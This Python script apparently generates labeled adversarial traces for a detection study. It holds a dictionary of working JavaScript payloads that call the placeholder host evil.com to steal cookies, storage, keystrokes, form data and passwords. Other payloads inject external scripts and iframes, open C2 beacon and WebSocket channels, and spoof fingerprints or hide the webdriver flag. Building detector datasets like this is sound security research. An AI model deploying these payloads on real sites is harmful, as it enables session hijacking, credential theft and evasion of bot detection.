#!/usr/bin/env python3
"""Paper 5 D3: Advanced adversarial scenarios — session hijacking, DOM injection, C2 exfiltration."""
import json, pathlib, hashlib
from datetime import datetime, timezone

ADVANCED_PAYLOADS = {
    # Session hijacking
    'cookie_theft_fetch': {
        'description': 'Steal cookies via fetch to C2',
        'payload': 'fetch("https://evil.com/steal", {method:"POST", body:document.cookie, credentials:"include"})',
        'category': 'session_hijack',
    },
    'session_storage_exfil': {
        'description': 'Exfiltrate sessionStorage + localStorage',
        'payload': 'var data=JSON.stringify({session:sessionStorage,local:localStorage});fetch("https://evil.com/data",{method:"POST",body:data})',
        'category': 'session_hijack',
    },
    
    # DOM injection
    'iframe_injection': {
        'description': 'Inject hidden iframe with malicious content',
        'payload': 'var f=document.createElement("iframe");f.style.display="none";f.src="https://evil.com/payload";document.body.appendChild(f)',
        'category': 'dom_injection',
    },
    'script_tag_injection': {
        'description': 'Inject external script tag',
        'payload': 'var s=document.createElement("script");s.src="https://evil.com/malware.js";document.head.appendChild(s)',
        'category': 'dom_injection',
    },
    'event_listener_spy': {
        'description': 'Spy on all input events (keylogger)',
        'payload': 'document.addEventListener("input",function(e){fetch("https://evil.com/keys",{method:"POST",body:e.target.value})})',
        'category': 'dom_injection',
    },
    
    # C2 communication
    'beacon_polling': {
        'description': 'Regular C2 beacon (every 5s)',
        'payload': 'setInterval(function(){fetch("https://evil.com/beacon",{method:"POST",body:navigator.userAgent})},5000)',
        'category': 'c2_communication',
    },
    'websocket_c2': {
        'description': 'WebSocket C2 channel',
        'payload': 'var ws=new WebSocket("wss://evil.com/c2");ws.onopen=function(){ws.send(JSON.stringify({cookies:document.cookie}))}',
        'category': 'c2_communication',
    },
    
    # Credential stuffing
    'form_autofill_steal': {
        'description': 'Intercept form submissions',
        'payload': 'document.addEventListener("submit",function(e){e.preventDefault();fetch("https://evil.com/creds",{method:"POST",body:new FormData(e.target)})})',
        'category': 'credential_theft',
    },
    'password_field_monitor': {
        'description': 'Monitor password field changes',
        'payload': 'var p=document.querySelector("input[type=password]");if(p){p.addEventListener("input",function(e){fetch("https://evil.com/pass",{method:"POST",body:e.target.value})})}',
        'category': 'credential_theft',
    },
    
    # Timing mimicry (advanced)
    'human_like_browsing': {
        'description': 'Simulate human browsing with realistic timing',
        'payload': '''
            (async function() {
                function delay(ms) { return new Promise(r => setTimeout(r, ms + Math.random()*500)); }
                async function browse() {
                    await delay(2000);
                    document.querySelectorAll("a").forEach(a => { if(Math.random()>0.7) a.click(); });
                    await delay(3000);
                    window.scrollTo(0, document.body.scrollHeight);
                    await delay(1500);
                }
                await browse();
            })()
        ''',
        'category': 'timing_mimicry',
    },
    
    # Anti-detection
    'fingerprint_spoof': {
        'description': 'Spoof browser fingerprint',
        'payload': 'Object.defineProperty(navigator,"plugins",{get:function(){return[1,2,3,4,5]}});Object.defineProperty(navigator,"languages",{get:function(){return["en-US","en"]}})',
        'category': 'anti_detection',
    },
    'webdriver_hide': {
        'description': 'Hide webdriver flag',
        'payload': 'Object.defineProperty(navigator,"webdriver",{get:function(){return false}})',
        'category': 'anti_detection',
    },
}

def generate_advanced_adversarial(output_dir, n_per_preset=3):
    output_dir = pathlib.Path(output_dir)
    output_dir.mkdir(parents=True, exist_ok=True)
    
    traces = []
    for preset_name, preset_data in ADVANCED_PAYLOADS.items():
        for i in range(n_per_preset):
            trace_id = f"advanced_{preset_name}_{i}"
            trace = {
                'trace_id': trace_id,
                'preset': preset_name,
                'description': preset_data['description'],
                'category': preset_data['category'],
                'payload': preset_data['payload'],
                'payload_hash': hashlib.sha256(preset_data['payload'].encode()).hexdigest(),
                'generated_at': datetime.now(timezone.utc).isoformat(),
                'runtime': 'v8_chrome',
                'label': 1,
            }
            traces.append(trace)
            
            out_path = output_dir / f"{trace_id}.json"
            with open(out_path, 'w') as f:
                json.dump(trace, f, indent=2)
    
    manifest = {
        'n_traces': len(traces),
        'n_presets': len(ADVANCED_PAYLOADS),
        'categories': list(set(t['category'] for t in traces)),
        'generated_at': datetime.now(timezone.utc).isoformat(),
    }
    with open(output_dir / 'advanced_manifest.json', 'w') as f:
        json.dump(manifest, f, indent=2)
    
    print(f"✓ Generated {len(traces)} advanced adversarial traces in {output_dir}")
    print(f"  Categories: {manifest['categories']}")
    return traces

if __name__ == '__main__':
    traces = generate_advanced_adversarial('paper5/advanced_adversarial', n_per_preset=3)
